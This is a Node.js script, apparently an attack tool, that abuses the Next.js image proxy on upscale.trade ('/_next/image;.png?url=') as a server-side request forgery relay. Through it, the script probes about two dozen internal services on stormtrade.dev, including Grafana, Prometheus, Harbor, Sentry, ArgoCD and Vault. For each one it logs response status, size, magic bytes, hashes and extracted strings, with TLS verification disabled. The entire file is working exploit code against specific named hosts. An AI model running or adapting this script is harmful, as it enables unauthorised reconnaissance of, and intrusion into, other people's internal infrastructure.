const https=require('https'),crypto=require('crypto');
const opts=[
 'https://grafana.k8s.stormtrade.dev/api/health',
 'https://grafana.k8s.stormtrade.dev/public/img/grafana_icon.svg',
 'https://grafana.k8s.stormtrade.dev/avatar/0000000000000000000000000000000000000000',
 'https://grafana.k8s.stormtrade.dev/render/d/test',
 'https://prometheus-vlan.k8s.stormtrade.dev/-/healthy',
 'https://prometheus-vlan.k8s.stormtrade.dev/api/v1/query?query=up',
 'https://sonarqube.k8s.stormtrade.dev/api/system/status',
 'https://sonarqube.k8s.stormtrade.dev/api/badges/measure?metric=coverage&project=test',
 'https://defectdojo.k8s.stormtrade.dev/login',
 'https://hubble.k8s.stormtrade.dev/',
 'https://documentation.k8s.stormtrade.dev/',
 'https://harbor.stormtrade.dev/api/v2.0/systeminfo',
 'https://harbor.stormtrade.dev/api/v2.0/projects/library/logo',
 'https://nexus.stormtrade.dev/service/rest/v1/status',
 'https://sentry.stormtrade.dev/avatar/1/',
 'https://sentry.stormtrade.dev/organization/avatar/1/',
 'https://argocd.k8s.stormtrade.dev/favicon.ico',
 'https://argocd.k8s.stormtrade.dev/api/badge?name=default',
 'https://landing.stormtrade.dev/favicon.ico',
 'https://landing.stormtrade.dev/og-image',
 'https://api.upscale.trade/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=x',
 'https://app.upscale.trade/favicon.ico',
 'https://vault.stormtrade.dev/favicon.ico',
 'https://posthog.stormtrade.dev/favicon.ico'
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:20000};const r=https.request(o,x=>{const ch=[];let n=0;x.on('data',d=>{n+=d.length;if(n<60000)ch.push(d)});x.on('end',()=>{const b=Buffer.concat(ch);const magic=b.slice(0,8).toString('hex');const h=crypto.createHash('sha256').update(b).digest('hex').slice(0,16);let str='';if(n>=200&&n<60000){const s=b.toString('latin1').replace(/[^\x20-\x7e]+/g,' ');str=(s.match(/[ -~]{4,}/g)||[]).slice(0,8).join(' | ').slice(0,300);}res({s:x.statusCode,len:n,magic,h,str});});});r.on('error',e=>res({s:'ERR',len:0,magic:'',h:'',str:String(e).slice(0,60)}));r.on('timeout',()=>{r.destroy();res({s:'TO',len:0,magic:'',h:'',str:''})});r.end();});}
(async()=>{
 for(const u of opts){const p='/_next/image;.png?url='+encodeURIComponent(u)+'&w=256&q=75';const r=await req('upscale.trade',p);console.log('OPTI',u,'S',r.s,'LEN',r.len,'MAGIC',r.magic,'SHA',r.h,'STR',r.str.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,3000));}
})();
